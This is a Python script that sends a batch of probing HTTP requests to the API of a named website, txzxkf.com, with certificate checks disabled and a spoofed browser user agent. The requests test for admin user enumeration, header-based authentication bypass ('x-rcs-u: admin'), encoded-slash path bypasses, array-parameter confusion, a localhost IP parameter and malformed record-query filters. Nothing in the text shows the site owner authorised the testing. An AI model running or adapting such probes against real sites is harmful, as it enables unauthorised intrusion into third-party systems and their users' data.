#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""PH10-EDGE-02: small read-only edge-case batch on txzxkf.com gateway (VPS only, 1 req/s)."""
import json, ssl, time, urllib.request, urllib.error
BASE="https://txzxkf.com"
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0"
V1="wvnj5nfobf3u6j2"; T1="gupwc8nxd7y87t1"
def call(method, path, hdr=None, body=None):
    h={"User-Agent":UA,"Accept":"application/json","Referer":BASE+"/"}; h.update(hdr or {})
    data=body.encode() if body is not None else None
    if data is not None: h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=20, context=CTX) as resp:
            return resp.status, resp.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace")
    except Exception as e:
        return -1, "ERR:%s"%e
VH={"x-rcs-visitor":V1,"x-rcs-client":"web","x-rcs-gate":"","x-rcs-epoch":"50"}
tests=[
 ("salt-admin","GET","/api/rcs/login-salt?u=admin",None,None),
 ("salt-nouser","GET","/api/rcs/login-salt?u=zzzznope_zz",None,None),
 ("blocks-visitorhdr","GET","/api/rcs/blocks",VH,None),
 ("me-visitorhdr","GET","/api/rcs/me",VH,None),
 ("me-xrcsu","GET","/api/rcs/me",{"x-rcs-u":"admin"},None),
 ("enc-slash1","GET","/api/rcs%2fme",None,None),
 ("enc-slash2","GET","/api%2frcs%2fme",None,None),
 ("refcheck-array","GET","/api/rcs/ref/check?code[]=x",None,None),
 ("linksverify-array","GET","/api/rcs/links/verify?code[]=x",None,None),
 ("linksverify-oldcode","GET","/api/rcs/links/verify?code=xnvnnufu",None,None),
 ("netinfo-ip-param","GET","/api/rcs/netinfo?ip=127.0.0.1",None,None),
 ("privacy-array","POST","/api/rcs/privacy/ticket?id[]=x",VH,"{}"),
 ("tickets-perpage-neg","GET","/api/collections/tickets/records?perPage=-1&filter="+urllib.parse.quote("user_id='%s'"%V1),VH,None),
 ("tickets-sort-bad","GET","/api/collections/tickets/records?sort=zzz_nope&filter="+urllib.parse.quote("user_id='%s'"%V1),VH,None),
 ("tickets-fields-bad","GET","/api/collections/tickets/records?fields=zzz_nope&filter="+urllib.parse.quote("user_id='%s'"%V1),VH,None),
]
import urllib.parse
for name,m,p,h,b in tests:
    st,body=call(m,p,h,b)
    print("%-24s %-4s %s %s %s" % (name, m, st, len(body), body[:220].replace("\n"," ")), flush=True)
    time.sleep(1.05)
